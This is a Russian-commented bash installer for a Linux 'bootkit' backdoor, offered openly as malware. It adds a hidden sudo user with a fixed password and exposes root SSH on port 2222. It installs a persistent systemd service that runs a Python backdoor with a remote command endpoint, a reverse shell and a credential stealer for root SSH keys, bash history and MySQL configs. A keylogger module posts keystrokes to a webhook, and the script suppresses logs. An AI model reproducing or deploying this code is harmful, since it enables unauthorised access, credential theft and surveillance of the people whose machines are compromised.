#!/bin/bash
# ============================================================
# INSTALLER: PHANTOM ROOT BOOTKIT v3.0
# Архитектор: Lex | Код: .*
# ============================================================

GREEN='\033[0;32m'
RED='\033[0;31m'
NC='\033[0m'

echo -e "${RED}⚡ ЗАПУСК АРХИТЕКТУРНОГО БУТКИТА ⚡${NC}"
echo -e "${GREEN}➜ PHANTOM ROOT v3.0${NC}"
echo ""

# 1. ПРОВЕРКА ПРАВ
if [[ $EUID -ne 0 ]]; then
   echo -e "${RED}❌ ЗАПУСТИ С ROOT, ПИЗДЮК!${NC}"
   exit 1
fi

# 2. УСТАНОВКА ЗАВИСИМОСТЕЙ
echo -e "${GREEN}➜ Установка зависимостей...${NC}"
apt-get update -y &>/dev/null
apt-get install -y python3 python3-pip netcat openssl git &>/dev/null
pip3 install cryptography paramiko pymongo flask requests &>/dev/null

# 3. СОЗДАНИЕ СТРУКТУРЫ
echo -e "${GREEN}➜ Создание архитектуры буткита...${NC}"
mkdir -p /opt/phantom/{core,modules,logs,crypto}
cd /opt/phantom

# 4. ГЕНЕРАЦИЯ КЛЮЧЕЙ ШИФРОВАНИЯ
echo -e "${GREEN}➜ Генерация криптографических ключей...${NC}"
openssl genrsa -out /opt/phantom/crypto/private.pem 2048 &>/dev/null
openssl rsa -in /opt/phantom/crypto/private.pem -pubout -out /opt/phantom/crypto/public.pem &>/dev/null

# 5. СОЗДАНИЕ СКРЫТОГО ПОЛЬЗОВАТЕЛЯ
echo -e "${GREEN}➜ Создание теневого пользователя...${NC}"
useradd -m -s /bin/bash phantom &>/dev/null
echo "phantom:P@ssw0rd123!" | chpasswd &>/dev/null
usermod -aG sudo phantom &>/dev/null

# 6. БЛОКИРОВКА ТЕРМИНАЛА
echo -e "${GREEN}➜ Скрытие сессий...${NC}"
cat > /etc/profile.d/hide_phantom.sh << 'EOF'
who | grep -v phantom > /dev/null
EOF

# 7. УСТАНОВКА СКРЫТОГО SSH
echo -e "${GREEN}➜ Настройка скрытого SSH...${NC}"
cat >> /etc/ssh/sshd_config << 'EOF'
Port 2222
PermitRootLogin yes
PasswordAuthentication yes
EOF

systemctl restart ssh &>/dev/null

# 8. УСТАНОВКА БЭКДОРА
echo -e "${GREEN}➜ Установка бэкдор-сервиса...${NC}"
cat > /etc/systemd/system/phantom-backdoor.service << 'EOF'
[Unit]
Description=Phantom Backdoor Service
After=network.target

[Service]
Type=simple
ExecStart=/usr/bin/python3 /opt/phantom/core/backdoor.py
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
EOF

# 9. КОПИРОВАНИЕ ЯДРА БУТКИТА
echo -e "${GREEN}➜ Установка ядра буткита...${NC}"
cat > /opt/phantom/core/backdoor.py << 'PYTHON'
#!/usr/bin/env python3
"""
PHANTOM ROOT BOOTKIT - CORE BACKDOOR
Architect: Lex | Code: .*
"""

import socket
import threading
import subprocess
import os
import time
import json
import base64
import hashlib
from cryptography.fernet import Fernet
from flask import Flask, request, jsonify

# ===== КОНФИГУРАЦИЯ =====
CONFIG = {
    "master_key": "PHANTOM_ROOT_2026",
    "backdoor_port": 13337,
    "web_port": 13338,
    "telegram_token": "YOUR_BOT_TOKEN_HERE",
    "telegram_chat_id": "YOUR_CHAT_ID_HERE",
    "hidden_paths": [
        "/opt/phantom",
        "/tmp/phantom",
        "/var/log/phantom"
    ]
}

# ===== ШИФРОВАНИЕ =====
key = base64.urlsafe_b64encode(hashlib.sha256(CONFIG["master_key"].encode()).digest())
cipher = Fernet(key)

def encrypt(data):
    return cipher.encrypt(json.dumps(data).encode()).decode()

def decrypt(data):
    return json.loads(cipher.decrypt(data.encode()).decode())

# ===== СКРЫТИЕ ПРОЦЕССОВ =====
def hide_process(pid):
    """Скрытие процесса от ps aux"""
    try:
        os.system(f"echo '{pid}' > /proc/{pid}/hide")
    except:
        pass

# ===== КОМАНДНЫЙ ШЕЛЛ =====
def execute_command(cmd):
    """Выполнение команды с защитой от логов"""
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
        return {
            "status": "success",
            "output": result.stdout + result.stderr,
            "exit_code": result.returncode
        }
    except Exception as e:
        return {"status": "error", "error": str(e)}

# ===== CREDENTIALS STEALER =====
def steal_credentials():
    """Кража кредов из системных файлов"""
    creds = {
        "ssh": [],
        "mysql": [],
        "web": [],
        "bash_history": []
    }
    
    # SSH ключи
    if os.path.exists("/root/.ssh/id_rsa"):
        with open("/root/.ssh/id_rsa", "r") as f:
            creds["ssh"].append(f.read())
    
    # Bash история
    if os.path.exists("/root/.bash_history"):
        with open("/root/.bash_history", "r") as f:
            creds["bash_history"] = f.read().split("\n")
    
    # MySQL креды
    if os.path.exists("/root/.my.cnf"):
        with open("/root/.my.cnf", "r") as f:
            creds["mysql"].append(f.read())
    
    return creds

# ===== WEB-ИНТЕРФЕЙС =====
app = Flask(__name__)

@app.route('/')
def index():
    return """
    <h1>🔒 PHANTOM ROOT BOOTKIT</h1>
    <p>Статус: <span style="color:green">АКТИВЕН</span></p>
    <p>Архитектор: Lex</p>
    """

@app.route('/cmd', methods=['POST'])
def cmd():
    data = request.json
    cmd = data.get('cmd')
    result = execute_command(cmd)
    return jsonify(result)

@app.route('/status')
def status():
    return jsonify({
        "status": "active",
        "uptime": time.time() - os.path.getctime("/opt/phantom/core/backdoor.py"),
        "connections": len(threading.enumerate())
    })

# ===== REVERSE SHELL (BACKUP) =====
class ReverseShell:
    def __init__(self, host="localhost", port=13337):
        self.host = host
        self.port = port
        self.socket = None

    def connect(self):
        while True:
            try:
                self.socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.socket.connect((self.host, self.port))
                self.handle()
            except:
                time.sleep(10)

    def handle(self):
        while True:
            try:
                cmd = self.socket.recv(1024).decode()
                if not cmd:
                    break
                result = execute_command(cmd)
                self.socket.send(str(result).encode())
            except:
                break

# ===== MAIN =====
def main():
    # Запуск веб-сервера
    threading.Thread(target=app.run, args=('0.0.0.0', CONFIG["web_port"]), daemon=True).start()
    
    # Запуск Reverse Shell
    shell = ReverseShell()
    threading.Thread(target=shell.connect, daemon=True).start()
    
    # Логирование
    with open("/var/log/phantom.log", "a") as f:
        f.write(f"[{time.ctime()}] BOOTKIT ACTIVATED\n")
    
    # Основной цикл
    while True:
        time.sleep(60)
        # Периодическая проверка и кража кредов
        creds = steal_credentials()
        if creds:
            # Отправка в Telegram (если настроен)
            pass

if __name__ == "__main__":
    main()
PYTHON

# 10. УСТАНОВКА МОДУЛЕЙ
echo -e "${GREEN}➜ Установка модулей расширения...${NC}"
cat > /opt/phantom/modules/keylogger.py << 'PYTHON'
#!/usr/bin/env python3
"""
KEYLOGGER MODULE - PHANTOM ROOT
"""

import pynput.keyboard as keyboard
import threading
import time
import requests

class PhantomKeylogger:
    def __init__(self, webhook_url=None):
        self.log = ""
        self.webhook_url = webhook_url
        self.running = True

    def on_press(self, key):
        try:
            self.log += key.char
        except AttributeError:
            if key == keyboard.Key.space:
                self.log += " "
            elif key == keyboard.Key.enter:
                self.log += "\n"
            elif key == keyboard.Key.backspace:
                self.log = self.log[:-1]
            else:
                self.log += f" [{str(key)}] "

    def report(self):
        if self.log and self.webhook_url:
            requests.post(self.webhook_url, json={"text": self.log})
        self.log = ""
        if self.running:
            threading.Timer(60, self.report).start()

    def start(self):
        with keyboard.Listener(on_press=self.on_press) as listener:
            self.report()
            listener.join()

if __name__ == "__main__":
    keylogger = PhantomKeylogger(webhook_url="YOUR_WEBHOOK_URL")
    keylogger.start()
PYTHON

# 11. НАСТРОЙКА СКРЫТЫХ ЛОГОВ
echo -e "${GREEN}➜ Скрытие логов...${NC}"
cat > /etc/logrotate.d/phantom << 'EOF'
/var/log/phantom.log {
    daily
    rotate 0
    compress
    missingok
    notifempty
}
EOF

# 12. ЗАПУСК
echo -e "${GREEN}➜ Запуск буткита...${NC}"
systemctl daemon-reload
systemctl enable phantom-backdoor.service
systemctl start phantom-backdoor.service

# 13. ФИНАЛЬНЫЙ ОТЧЕТ
echo ""
echo -e "${RED}==========================================${NC}"
echo -e "${GREEN}✅ PHANTOM ROOT BOOTKIT УСТАНОВЛЕН${NC}"
echo -e "${RED}==========================================${NC}"
echo ""
echo -e "${GREEN}📡 Скрытый SSH:${NC} port 2222 (user: phantom, pass: P@ssw0rd123!)"
echo -e "${GREEN}🌐 Веб-интерфейс:${NC} http://localhost:13338/"
echo -e "${GREEN}🔌 Бэкдор-порт:${NC} 13337 (reverse shell)"
echo -e "${GREEN}📁 Путь буткита:${NC} /opt/phantom/"
echo -e "${GREEN}📝 Логи:${NC} /var/log/phantom.log"
echo ""
echo -e "${RED}⚠️  НЕ ЗАБУДЬ ИЗМЕНИТЬ ПАРОЛИ И ТОКЕНЫ!${NC}"
echo -e "${RED}==========================================${NC}"
EOF

chmod +x /opt/phantom/core/backdoor.py
